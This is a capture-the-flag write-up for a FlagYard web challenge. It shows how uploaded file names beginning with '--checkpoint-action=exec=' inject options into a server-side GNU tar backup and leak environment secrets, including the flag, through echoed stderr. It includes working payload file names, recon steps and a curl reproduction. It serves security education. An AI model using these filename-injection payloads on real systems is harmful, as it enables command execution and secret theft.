# FsaaS (File Sharing as a Service)

## Category
Web (FlagYard, easy, 110 pts) — Flask/WSGI behind Apache

## Summary
A Flask file-sharing app whose **File Backup** feature hands the uploaded **file names**
straight to GNU tar:

```
tar -czf backup_txt.tar.gz *.txt      # shell + glob, run in /app/uploads
```

Any file whose name begins with `-` is therefore parsed by tar as a **command-line option**
(argv injection). Registered users can upload files with arbitrary names, so one uploaded file
named

```
--checkpoint-action=exec=ls $(env) #.txt
```

turns the archive job into command execution: GNU tar runs `--checkpoint-action=exec=<cmd>` at
every checkpoint (default interval: 10 files), and the app echoes tar's **stderr** into the
"Backup Results" page. `ls $(env)` expands every environment variable into an argument, so each
one comes back as `ls: cannot access 'KEY=value': No such file or directory` — including
`DYN_FLAG=FlagY{...}`.

**Flag (this instance): `FlagY{eb37d6ea55c6eda3268a13344a1f341b}`** — the public writeup's
`FlagY{d6aa422dd74cba54990818f45ce14786}` belongs to a different instance.

Why the odd name works:
* it **ends in `.txt`** → passes the upload extension whitelist and is matched by the `*.txt` glob;
* `#.txt` is a **shell comment** → the mandatory extension never becomes part of the executed command;
* `ls $(env)` needs no `/` (a filename can never contain a slash) and leaks through stderr.

## Steps
1. **Recon.** `GET /` → upload form (`name="file"`, `accept` is client-side only), a *File Backup*
   form (`file_type` ∈ txt/pdf/jpg/png/zip) and a *File Analysis* form (`filename`). The listing
   exposes `GET /download/<name>` and `GET /delete/<name>`.
2. **Confirm the tar call.** `POST /backup` with `file_type=pdf` replies with
   `tar: *.pdf: Cannot stat: No such file or directory` → the command is a **shell-built tar**
   whose glob is `*.<type>` and whose stderr is rendered back to the client.
3. **Confirm argv injection.** Upload a file named `--checkpoint=1.txt` and run the backup:
   `tar: --checkpoint value is not an integer` → the uploaded **filename was parsed as a tar
   option**.
4. **Payload.** Upload `--checkpoint-action=exec=ls $(env) #.txt` plus enough ordinary `.txt`
   files to pass the 10-file checkpoint interval (payload + 9 fillers, 10 total).
5. **Run the backup** (`POST /backup file_type=txt`) and read the flag out of the tar stderr,
   e.g. `ls: cannot access 'DYN_FLAG=FlagY{eb37d6ea55c6eda3268a13344a1f341b}': No such file or directory`.

## Verification
* argv injection proven by the two tar diagnostics above (`--checkpoint value is not an integer`
  for the `--…` filename; `*.pdf: Cannot stat` for the plain glob) — both echoed by the app.
* execution context confirms Flask/waitress + GNU tar: the leak also shows `TAR_ARCHIVE=backup_txt.tar.gz`,
  `TAR_FORMAT=gnu`, `TAR_BLOCKING_FACTOR=20`, `LC_CTYPE=C.UTF-8`, `_=/usr/local/bin/waitress-serve`.
* the flag was read **twice with two different payloads**, consistent:
  | read | payload | result |
  |---|---|---|
  | 1 | `--checkpoint-action=exec=ls $(env) #.txt` | `FlagY{eb37d6ea55c6eda3268a13344a1f341b}` (via `ls: cannot access 'DYN_FLAG=…'`) |
  | 2 | `--checkpoint-action=exec=echo $(env) >&2 #.txt` | same value (via a full env dump on stderr) |

Dead ends checked and ruled out (useful negatives): `/analyze` answers
`Error processing .<ext> files` for every supported extension whether or not the file exists (no
reader, no oracle); `/download/../…` traversal is rejected (Werkzeug `send_from_directory` → 404,
`..%2f` → 404, multiple `../` → proxy 400); `file_type` is strictly whitelisted (anything else
re-renders the home page); the backup archives in the uploads dir contain only the matched
uploads, not the flag file.

## Reproduce
```bash
cd FLAG_YARD/FsaaS
python3 solve_fsaas_local.py http://k9604aecf05c10236c77fa7a2ed5271ec.playat.flagyard.com
# manual:
#  1) upload "--checkpoint-action=exec=ls $(env) #.txt" (name preserved verbatim)
#  2) upload 9 filler .txt files (checkpoint interval = 10)
#  3) curl -s -d 'file_type=txt' http://<host>/backup | grep -o 'FlagY{[^}]*}'
```
Recon/probe scripts used while building the chain: `recon.py`, `probe2.py`, `probe_analyze.py`,
`probe_download.py`, and the local gadget study `tar_filename_experiment.py`.
Public reference kept in `extracted/`: `fares_solve_fsaas.py` + `fares_FsaaS_Writeup.md`
(same chain — its hard-coded flag is another instance's).

## Techniques
`TarArgvInjectionViaFilenames` · `TarCheckpointActionExec` (`--checkpoint-action=exec=`) ·
`StderrExfilViaLsEnv` (`ls $(env)` → `cannot access 'KEY=value'`) · `ShellCommentToSatisfyExtensionFilter` (`#.txt`).

## Flag
FlagY{eb37d6ea55c6eda3268a13344a1f341b}
